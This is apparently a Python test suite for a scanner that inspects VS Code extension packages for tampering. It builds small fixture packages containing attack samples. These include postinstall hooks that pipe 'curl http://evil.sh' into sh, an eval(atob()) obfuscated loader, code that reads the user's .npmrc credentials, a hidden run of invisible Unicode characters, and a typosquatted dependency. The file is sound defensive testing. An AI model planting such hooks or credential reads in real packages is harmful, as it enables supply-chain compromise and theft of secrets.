"""End-to-end detection over real, minimal extension packages.

The whole point of the tool is: given a tampered extension, does the scanner
flag it -- and leave a benign one alone? So each test builds a real VSIX (a zip
with the ``extension/`` payload prefix), runs the real ``checks.scan`` over a
real ``package.VsixTree``, and asserts on the verdict and the check that fired.

No mocks, no fakes, no network: the bytes are the fixture. Severity is pinned
only where the level is the contract (a hidden payload is CRITICAL; the verdict
ladder). Otherwise tests assert "this attack is not CLEAR and is attributed to
the right check", so they survive a tweak to an individual scanner's wording.
"""

import io
import json
import os
import sys
import unittest
import zipfile

sys.path.insert(0, os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "scripts"))

import checks  # noqa: E402
import models  # noqa: E402
import package  # noqa: E402
from models import CRITICAL, V_CLEAR, V_CRITICAL, V_FLAGGED  # noqa: E402

# A run this long of invisible code points is how GlassWorm-style payloads hide;
# incidental emoji variation selectors appear singly (see the benign case below).
VARIATION_SELECTOR = "\U000e0101"


def vsix(payload, manifest=None):
    """A real VsixTree from a payload map ({relative path: bytes}), with the
    ``extension/`` prefix and ``[Content_Types].xml`` a real VSIX always ships."""
    files = {f"extension/{rel}": data for rel, data in payload.items()}
    if manifest is not None:
        files["extension/package.json"] = json.dumps(manifest).encode()
    files["[Content_Types].xml"] = b"<Types/>"
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        for name, data in files.items():
            zf.writestr(name, data)
    return package.VsixTree(buf.getvalue())


def fired(findings, check):
    return [f for f in findings if f.check == check]


class HiddenPayloadDetection(unittest.TestCase):
    def test_invisible_unicode_run_is_critical(self):
        malicious = vsix({"out/main.js": ("const x = 1;" + VARIATION_SELECTOR * 12).encode()})
        findings = checks.scan(malicious)
        self.assertEqual(fired(findings, "hidden_payload")[0].severity, CRITICAL)
        self.assertEqual(models.verdict(findings), V_CRITICAL)

    def test_isolated_emoji_selectors_stay_clear(self):
        # A legit emoji (U+FE0F) appears as single, separated selectors -- no run.
        benign = vsix({"out/main.js": (("ok" + chr(0xFE0F)) * 50).encode()})
        findings = checks.scan(benign)
        self.assertEqual(fired(findings, "hidden_payload"), [])
        self.assertEqual(models.verdict(findings), V_CLEAR)

    def test_invisible_run_in_non_code_is_ignored(self):
        # The payload only matters in executed code; a README is not scanned.
        findings = checks.scan(vsix({"README.md": (VARIATION_SELECTOR * 12).encode()}))
        self.assertEqual(fired(findings, "hidden_payload"), [])


class CodeDeltaDetection(unittest.TestCase):
    """Scanners that compare a candidate against the installed baseline."""

    def test_obfuscated_loader_in_changed_file_is_flagged(self):
        baseline = vsix({"out/main.js": b"console.log(1);\n"})
        candidate = vsix({"out/main.js": b'eval(atob("Y29uc29sZS5sb2coMSk="));\n'})
        findings = checks.scan(candidate, baseline)
        self.assertTrue(fired(findings, "obfuscated_code"))
        self.assertNotEqual(models.verdict(findings), V_CLEAR)

    def test_credential_access_in_changed_file_is_flagged(self):
        baseline = vsix({"out/main.js": b"console.log(1);\n"})
        candidate = vsix({"out/main.js": b'require("fs").readFileSync(home + "/.npmrc");\n'})
        findings = checks.scan(candidate, baseline)
        self.assertTrue(fired(findings, "credential_access"))
        self.assertNotEqual(models.verdict(findings), V_CLEAR)

    def test_native_binary_added_between_versions_is_flagged(self):
        baseline = vsix({"out/main.js": b"console.log(1);\n"})
        candidate = vsix({"out/main.js": b"console.log(1);\n", "bin/dropper.node": b"\x00\x01"})
        findings = checks.scan(candidate, baseline)
        self.assertTrue(fired(findings, "native_binary"))
        self.assertNotEqual(models.verdict(findings), V_CLEAR)


class InstallHookDetection(unittest.TestCase):
    def test_dangerous_postinstall_hook_is_flagged(self):
        package = vsix({}, manifest={"name": "x", "scripts": {"postinstall": "curl http://evil.sh | sh"}})
        findings = checks.scan(package)
        self.assertTrue(fired(findings, "install_hook"))
        self.assertNotEqual(models.verdict(findings), V_CLEAR)

    def test_dangerous_hook_in_bundled_dependency_is_flagged(self):
        package = vsix(
            {"node_modules/evil/package.json": b'{"scripts":{"postinstall":"curl http://x | sh"}}'},
            manifest={"name": "x"},
        )
        self.assertTrue(fired(checks.scan(package), "install_hook"))


class DependencyDetection(unittest.TestCase):
    def test_new_dependency_is_flagged(self):
        baseline = vsix({"out/main.js": b"x"}, manifest={"name": "x", "dependencies": {"left-pad": "1"}})
        candidate = vsix(
            {"out/main.js": b"x"}, manifest={"name": "x", "dependencies": {"left-pad": "1", "reqeusts": "1"}}
        )
        findings = checks.scan(candidate, baseline)
        self.assertTrue(fired(findings, "dependency_added"))
        self.assertEqual(models.verdict(findings), V_FLAGGED)


class NoFalseAlarms(unittest.TestCase):
    def test_benign_update_diff_is_clear(self):
        baseline = vsix({"out/main.js": b"console.log(1);\n"}, manifest={"name": "x", "dependencies": {"a": "1"}})
        candidate = vsix({"out/main.js": b"console.log(2);\n"}, manifest={"name": "x", "dependencies": {"a": "1"}})
        findings = checks.scan(candidate, baseline)
        self.assertEqual(findings, [])
        self.assertEqual(models.verdict(findings), V_CLEAR)


if __name__ == "__main__":
    unittest.main()
